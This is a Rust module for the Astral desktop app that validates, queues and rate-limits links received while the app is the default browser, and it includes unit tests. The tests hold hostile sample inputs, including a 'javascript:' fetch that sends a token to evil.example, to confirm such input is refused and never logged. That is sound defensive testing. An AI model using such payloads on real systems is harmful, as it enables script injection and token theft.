//! Astral as the operating system's default web browser (issue #83).
//!
//! This module is the receiving half, and it is deliberately free of platform
//! code so every rule in it is unit-tested on every OS: what counts as an
//! acceptable incoming link, how a command line is read, and the queue that
//! holds links which arrive before the frontend can open them. The per-OS
//! status and "make it the default" calls live in `commands/default_browser.rs`;
//! the OS registration itself lives in `Info.plist` (macOS),
//! `windows/installer-hooks.nsh` and `windows/default-browser.wxs` (Windows)
//! and `linux/astral.desktop` (Linux).
//!
//! ## What is accepted, and what is refused
//!
//! A link handed to a default browser is input from any program on the machine,
//! so it is treated as hostile. Only absolute `http` and `https` URLs with a
//! host are accepted, at most [`MAX_URL_LEN`] bytes, with no control characters.
//! Everything else is refused and logged, never executed, evaluated or opened by
//! another handler: `javascript:`, `data:`, `file:`, custom schemes, relative
//! paths and plain words.
//!
//! `file:` is refused on purpose. A browser panel only ever loads `http(s)`
//! (`commands/browser.rs`), and there is no existing safe path that opens a local
//! file in a panel. Adding one would widen what a panel may read from disk, which
//! is a decision of its own. For the same reason Astral does not register for
//! `.html`/`.htm` files (macOS lists the type as an alternate only): it would
//! claim files it then refuses.

use std::collections::VecDeque;
use std::sync::Mutex;
use std::time::{Duration, Instant};

use tauri::ipc::Channel;
use tauri::{AppHandle, Manager, Runtime};

/// Longest URL accepted, in bytes. Browsers take far longer ones, but nothing a
/// person opens from another program needs more than this.
pub const MAX_URL_LEN: usize = 8192;

/// Most links read from one command line, or from one macOS "open" event.
pub const MAX_URLS_PER_LAUNCH: usize = 16;

/// Most links held while the frontend is not ready. Past this the newest are
/// dropped, so a runaway sender cannot grow memory.
pub const MAX_QUEUED: usize = 64;

/// Most links admitted per [`RATE_WINDOW`]. A program that can start Astral with
/// a URL can do it in a loop; each link is a new browser panel.
pub const MAX_LINKS_PER_WINDOW: usize = 5;
pub const RATE_WINDOW: Duration = Duration::from_secs(1);

/// The command-line marker the Windows registration puts before the URL
/// (`"<exe>" --astral-url "%1"`), so that exactly one argument is the link.
pub const URL_MARKER: &str = "--astral-url";

/// `Some(normalised url)` when `raw` is an `http(s)` URL Astral may open.
pub fn validate_incoming(raw: &str) -> Option<String> {
    let raw = raw.trim();
    if raw.is_empty() || raw.len() > MAX_URL_LEN {
        return None;
    }
    // `Url::parse` silently strips tabs and newlines, which would let a value
    // pass here that is not the value that was sent.
    if raw.chars().any(|c| c.is_control() || c.is_whitespace()) {
        return None;
    }
    let url = url::Url::parse(raw).ok()?;
    if !matches!(url.scheme(), "http" | "https") || url.host_str().is_none_or(str::is_empty) {
        return None;
    }
    Some(url.to_string())
}

/// The acceptable links in a command line. `args[0]` is the executable and is
/// skipped.
///
/// With [`URL_MARKER`] present (the Windows registration) the link is exactly
/// the one argument after it and everything else is ignored. Without it (Linux
/// `Exec=... %u`, a developer's `cargo run -- <url>`) every argument that is not
/// a flag is tried. At most [`MAX_URLS_PER_LAUNCH`] are returned.
pub fn urls_from_args(args: &[String]) -> Vec<String> {
    let rest = args.get(1..).unwrap_or(&[]);
    if let Some(at) = rest.iter().position(|a| a == URL_MARKER) {
        return rest.get(at + 1).and_then(|a| validate_incoming(a)).into_iter().collect();
    }
    rest.iter()
        .filter(|a| !a.starts_with('-'))
        .filter_map(|a| validate_incoming(a))
        .take(MAX_URLS_PER_LAUNCH)
        .collect()
}

/// Where delivered links go: the main window's channel. A trait so the queue is
/// tested without a webview.
pub trait LinkSink: Send + 'static {
    /// `false` when the link could not be handed over.
    fn deliver(&self, url: &str) -> bool;
}

impl LinkSink for Channel<String> {
    fn deliver(&self, url: &str) -> bool {
        self.send(url.to_string()).is_ok()
    }
}

/// A rolling window: at most `max` admissions in any `window`.
#[derive(Debug)]
pub struct RateLimit {
    max: usize,
    window: Duration,
    seen: VecDeque<Instant>,
}

impl RateLimit {
    pub fn new(max: usize, window: Duration) -> Self {
        Self { max, window, seen: VecDeque::new() }
    }

    pub fn allow(&mut self, now: Instant) -> bool {
        while self.seen.front().is_some_and(|t| now.duration_since(*t) >= self.window) {
            self.seen.pop_front();
        }
        if self.seen.len() < self.max {
            self.seen.push_back(now);
            true
        } else {
            false
        }
    }
}

/// Links waiting for the frontend, and the channel they go through afterwards.
///
/// Delivery is a [`Channel`] the main window hands over (`default_browser_subscribe`)
/// and not an app-wide event: any webview that may emit events could forge an
/// event, and only the main window can obtain the channel.
pub struct LinkQueue<S = Channel<String>> {
    inner: Mutex<QueueState<S>>,
    rate: Mutex<RateLimit>,
}

struct QueueState<S> {
    sink: Option<S>,
    pending: VecDeque<String>,
}

impl<S: LinkSink> Default for LinkQueue<S> {
    fn default() -> Self {
        Self {
            inner: Mutex::new(QueueState { sink: None, pending: VecDeque::new() }),
            rate: Mutex::new(RateLimit::new(MAX_LINKS_PER_WINDOW, RATE_WINDOW)),
        }
    }
}

impl<S: LinkSink> LinkQueue<S> {
    /// Whether one more link may be taken now.
    pub fn admit(&self, now: Instant) -> bool {
        self.rate.lock().unwrap_or_else(|e| e.into_inner()).allow(now)
    }

    /// Deliver the link, or queue it while nobody listens (or when the listener
    /// is gone). Past [`MAX_QUEUED`] the newest is dropped.
    pub fn push(&self, url: String) {
        let mut state = self.inner.lock().unwrap_or_else(|e| e.into_inner());
        if let Some(sink) = &state.sink {
            if sink.deliver(&url) {
                return;
            }
            state.sink = None;
        }
        if state.pending.len() < MAX_QUEUED {
            state.pending.push_back(url);
        } else {
            tracing::warn!("default browser: queue full, dropped a link");
        }
    }

    /// The page that held the channel is gone (a reload): links queue again until
    /// the next [`LinkQueue::subscribe`]. A send to a dead page still reports
    /// success, so the channel cannot be left in place to find out.
    pub fn unsubscribe(&self) {
        self.inner.lock().unwrap_or_else(|e| e.into_inner()).sink = None;
    }

    /// The frontend is listening: take the channel and hand back everything held,
    /// in arrival order. One lock covers both steps, so a link is either in the
    /// returned list or delivered through the channel after it, never both and
    /// never neither.
    pub fn subscribe(&self, sink: S) -> Vec<String> {
        let mut state = self.inner.lock().unwrap_or_else(|e| e.into_inner());
        state.sink = Some(sink);
        state.pending.drain(..).collect()
    }
}

/// What [`admit_values`] did with a batch, as counts: the values themselves are
/// never logged, because they come from another program and may carry a token.
#[derive(Debug, Default, PartialEq, Eq)]
pub struct Admitted {
    pub accepted: usize,
    pub refused: usize,
    pub rate_limited: usize,
}

/// Validate each value, apply the rate limit, and queue or deliver what passes.
pub fn admit_values<S, I, V>(queue: &LinkQueue<S>, values: I, now: Instant) -> Admitted
where
    S: LinkSink,
    I: IntoIterator<Item = V>,
    V: AsRef<str>,
{
    let mut out = Admitted::default();
    for raw in values {
        let Some(url) = validate_incoming(raw.as_ref()) else {
            out.refused += 1;
            continue;
        };
        if !queue.admit(now) {
            out.rate_limited += 1;
            continue;
        }
        queue.push(url);
        out.accepted += 1;
    }
    if out.refused > 0 {
        tracing::warn!(count = out.refused, "default browser: refused incoming values that are not http(s) URLs");
    }
    if out.rate_limited > 0 {
        tracing::warn!(count = out.rate_limited, "default browser: dropped links over the rate limit");
    }
    out
}

/// Admit what the OS handed over, and bring the window forward when any was
/// accepted.
pub fn handle_incoming<R: Runtime, I, V>(app: &AppHandle<R>, values: I)
where
    I: IntoIterator<Item = V>,
    V: AsRef<str>,
{
    let queue = app.state::<LinkQueue>();
    if admit_values(&queue, values, Instant::now()).accepted > 0 {
        focus_main_window(app);
    }
}

/// Show, un-minimise and focus the main window.
///
/// `get_window`, not `get_webview_window`: once a browser panel's webview is a
/// child of the main window, Tauri no longer counts it as a "webview window"
/// and `get_webview_window` returns `None`, so a link that arrived while any
/// panel was open did not bring Astral forward.
pub fn focus_main_window<R: Runtime>(app: &AppHandle<R>) {
    if let Some(window) = app.get_window(crate::commands::browser::MAIN_WINDOW) {
        let _ = window.show();
        let _ = window.unminimize();
        let _ = window.set_focus();
    }
}

/// Candidate `.desktop` names Astral may be installed under on Linux. The
/// bundler names the file after the product or the binary depending on the
/// version, so the status check and the setter try each.
pub fn desktop_file_candidates(binary_stem: Option<&str>) -> Vec<String> {
    let mut out = vec!["Astral.desktop".to_string(), "astral.desktop".to_string()];
    if let Some(stem) = binary_stem.filter(|s| !s.is_empty()) {
        out.push(format!("{stem}.desktop"));
    }
    out.dedup();
    out
}

/// Whether `xdg-settings get default-web-browser` output names Astral.
pub fn xdg_output_is_astral(output: &str, candidates: &[String]) -> bool {
    let value = output.trim();
    candidates.iter().any(|c| c.eq_ignore_ascii_case(value))
}

/// Whether a Windows `UserChoice` ProgId is the one the installer registers.
pub fn windows_progid_is_astral(prog_id: &str) -> bool {
    prog_id.trim().eq_ignore_ascii_case("AstralURL")
}

/// The Windows Settings page for Astral. A per-machine install registers under
/// HKLM only, and Windows then wants `registeredAppMachine`.
pub fn windows_settings_uri(user_registered: bool, machine_registered: bool) -> &'static str {
    if machine_registered && !user_registered {
        "ms-settings:defaultapps?registeredAppMachine=Astral"
    } else {
        "ms-settings:defaultapps?registeredAppUser=Astral"
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn accepts_http_and_https_only() {
        assert_eq!(validate_incoming("https://example.com/a?b=1#c").as_deref(), Some("https://example.com/a?b=1#c"));
        assert_eq!(validate_incoming("  http://example.com  ").as_deref(), Some("http://example.com/"));
        for bad in [
            "",
            "example.com",
            "javascript:alert(1)",
            "data:text/html,<script>1</script>",
            "file:///tmp/a.html",
            "ftp://example.com/",
            "mailto:a@b.c",
            "astral://x",
            "https://",
            "/tmp/a.html",
            "C:\\a.html",
            "--new-window",
        ] {
            assert_eq!(validate_incoming(bad), None, "{bad:?} must be refused");
        }
    }

    #[test]
    fn refuses_control_characters_and_embedded_whitespace() {
        assert_eq!(validate_incoming("https://exa\nmple.com/"), None);
        assert_eq!(validate_incoming("https://example.com/\t"), Some("https://example.com/".into()));
        assert_eq!(validate_incoming("https://example.com/a b"), None);
        assert_eq!(validate_incoming("https://example.com/\u{0}"), None);
    }

    #[test]
    fn caps_the_length() {
        let ok = format!("https://example.com/{}", "a".repeat(MAX_URL_LEN - 20));
        assert_eq!(ok.len(), MAX_URL_LEN);
        assert!(validate_incoming(&ok).is_some());
        assert!(validate_incoming(&format!("{ok}a")).is_none());
    }

    #[test]
    fn argv_skips_the_executable_and_flags() {
        let args: Vec<String> = ["/Applications/Astral", "--flag", "https://a.example/", "file:///x.html", "-psn_0_1", "http://b.example/"]
            .iter()
            .map(|s| s.to_string())
            .collect();
        assert_eq!(urls_from_args(&args), vec!["https://a.example/".to_string(), "http://b.example/".to_string()]);
        // An executable path that looks like a URL is still the executable.
        assert!(urls_from_args(&["https://a.example/".to_string()]).is_empty());
        assert!(urls_from_args(&[]).is_empty());
    }

    #[test]
    fn argv_is_capped() {
        let mut args = vec!["astral".to_string()];
        args.extend((0..100).map(|i| format!("https://example.com/{i}")));
        assert_eq!(urls_from_args(&args).len(), MAX_URLS_PER_LAUNCH);
    }

    #[derive(Clone, Default)]
    struct Collect(std::sync::Arc<Mutex<Vec<String>>>);
    impl LinkSink for Collect {
        fn deliver(&self, url: &str) -> bool {
            self.0.lock().unwrap().push(url.to_string());
            true
        }
    }
    struct Dead;
    impl LinkSink for Dead {
        fn deliver(&self, _url: &str) -> bool {
            false
        }
    }

    #[test]
    fn links_before_the_frontend_is_ready_are_queued_in_order_and_not_lost() {
        let q = LinkQueue::<Collect>::default();
        q.push("https://a.example/".into());
        q.push("https://b.example/".into());
        let sink = Collect::default();
        let held = q.subscribe(sink.clone());
        assert_eq!(held, vec!["https://a.example/".to_string(), "https://b.example/".to_string()]);
        // Later links go through the channel and are never queued or delivered twice.
        q.push("https://c.example/".into());
        assert_eq!(*sink.0.lock().unwrap(), vec!["https://c.example/".to_string()]);
        assert!(q.subscribe(Collect::default()).is_empty());
    }

    #[test]
    fn a_dead_channel_falls_back_to_the_queue() {
        let q = LinkQueue::<Dead>::default();
        q.subscribe(Dead);
        q.push("https://a.example/".into());
        q.push("https://b.example/".into());
        // The undelivered links are held for the next subscriber.
        assert_eq!(q.inner.lock().unwrap().pending.len(), 2);
    }

    #[test]
    fn after_a_reload_links_queue_until_the_page_subscribes_again() {
        let q = LinkQueue::<Collect>::default();
        let first = Collect::default();
        q.subscribe(first.clone());
        q.push("https://before.example/".into());
        // The main window reloads: its channel is dead but would still accept sends.
        q.unsubscribe();
        q.push("https://during.example/".into());
        assert_eq!(*first.0.lock().unwrap(), vec!["https://before.example/".to_string()], "nothing goes to the old channel");
        let second = Collect::default();
        assert_eq!(q.subscribe(second.clone()), vec!["https://during.example/".to_string()]);
        q.push("https://after.example/".into());
        assert_eq!(*second.0.lock().unwrap(), vec!["https://after.example/".to_string()]);
    }

    #[test]
    fn the_queue_is_bounded() {
        let q = LinkQueue::<Collect>::default();
        for i in 0..(MAX_QUEUED + 10) {
            q.push(format!("https://example.com/{i}"));
        }
        let held = q.subscribe(Collect::default());
        assert_eq!(held.len(), MAX_QUEUED);
        assert_eq!(held[0], "https://example.com/0");
    }

    #[test]
    fn the_rate_limit_is_rolling() {
        let mut r = RateLimit::new(5, Duration::from_secs(1));
        let t0 = Instant::now();
        assert!((0..5).all(|_| r.allow(t0)));
        assert!(!r.allow(t0 + Duration::from_millis(500)));
        assert!(r.allow(t0 + Duration::from_millis(1001)));
    }

    #[test]
    fn a_burst_of_links_is_cut_off_and_counted() {
        let q = LinkQueue::<Collect>::default();
        let urls: Vec<String> = (0..20).map(|i| format!("https://example.com/{i}")).collect();
        let out = admit_values(&q, urls.iter(), Instant::now());
        assert_eq!(out, Admitted { accepted: MAX_LINKS_PER_WINDOW, refused: 0, rate_limited: 20 - MAX_LINKS_PER_WINDOW });
    }

    #[test]
    fn the_marker_selects_exactly_one_argument() {
        let args = |v: &[&str]| v.iter().map(|s| s.to_string()).collect::<Vec<_>>();
        assert_eq!(urls_from_args(&args(&["astral.exe", URL_MARKER, "https://a.example/"])), vec!["https://a.example/".to_string()]);
        // Anything else on the line is ignored once the marker is there.
        assert_eq!(
            urls_from_args(&args(&["astral.exe", "https://evil.example/", URL_MARKER, "https://a.example/", "https://b.example/"])),
            vec!["https://a.example/".to_string()]
        );
        // The marker's argument is validated, and a marker with nothing after it opens nothing.
        assert!(urls_from_args(&args(&["astral.exe", URL_MARKER, "file:///x.html"])).is_empty());
        assert!(urls_from_args(&args(&["astral.exe", URL_MARKER])).is_empty());
    }

    /// A writer that keeps what the subscriber prints.
    #[derive(Clone, Default)]
    struct Buf(std::sync::Arc<Mutex<Vec<u8>>>);
    impl std::io::Write for Buf {
        fn write(&mut self, b: &[u8]) -> std::io::Result<usize> {
            self.0.lock().unwrap().extend_from_slice(b);
            Ok(b.len())
        }
        fn flush(&mut self) -> std::io::Result<()> {
            Ok(())
        }
    }
    impl<'a> tracing_subscriber::fmt::MakeWriter<'a> for Buf {
        type Writer = Buf;
        fn make_writer(&'a self) -> Buf {
            self.clone()
        }
    }

    #[test]
    fn refusals_are_logged_without_the_value() {
        let buf = Buf::default();
        let subscriber = tracing_subscriber::fmt().with_writer(buf.clone()).with_ansi(false).finish();
        let q = LinkQueue::<Collect>::default();
        let secret = "javascript:fetch('https://evil.example/?t=SECRETTOKEN')";
        tracing::subscriber::with_default(subscriber, || {
            let out = admit_values(&q, [secret, "file:///home/user/private.html"], Instant::now());
            assert_eq!(out.refused, 2);
        });
        let log = String::from_utf8(buf.0.lock().unwrap().clone()).unwrap();
        assert!(log.contains("refused"), "the refusal is logged: {log}");
        for leak in ["SECRETTOKEN", "evil.example", "private.html", "javascript"] {
            assert!(!log.contains(leak), "the log must not contain {leak}: {log}");
        }
    }

    #[test]
    fn the_windows_settings_page_follows_where_the_install_registered() {
        assert!(windows_settings_uri(true, false).ends_with("registeredAppUser=Astral"));
        assert!(windows_settings_uri(false, true).ends_with("registeredAppMachine=Astral"));
        assert!(windows_settings_uri(true, true).ends_with("registeredAppUser=Astral"));
        assert!(windows_settings_uri(false, false).ends_with("registeredAppUser=Astral"));
    }

    #[test]
    fn linux_status_matches_the_installed_desktop_file() {
        let c = desktop_file_candidates(Some("astral-desktop"));
        assert!(xdg_output_is_astral("Astral.desktop\n", &c));
        assert!(xdg_output_is_astral("astral-desktop.desktop", &c));
        assert!(!xdg_output_is_astral("firefox.desktop\n", &c));
        assert!(!xdg_output_is_astral("", &c));
    }

    #[test]
    fn windows_status_matches_the_registered_prog_id() {
        assert!(windows_progid_is_astral("AstralURL"));
        assert!(windows_progid_is_astral("astralurl "));
        assert!(!windows_progid_is_astral("ChromeHTML"));
        assert!(!windows_progid_is_astral("AstralURLx"));
    }
}
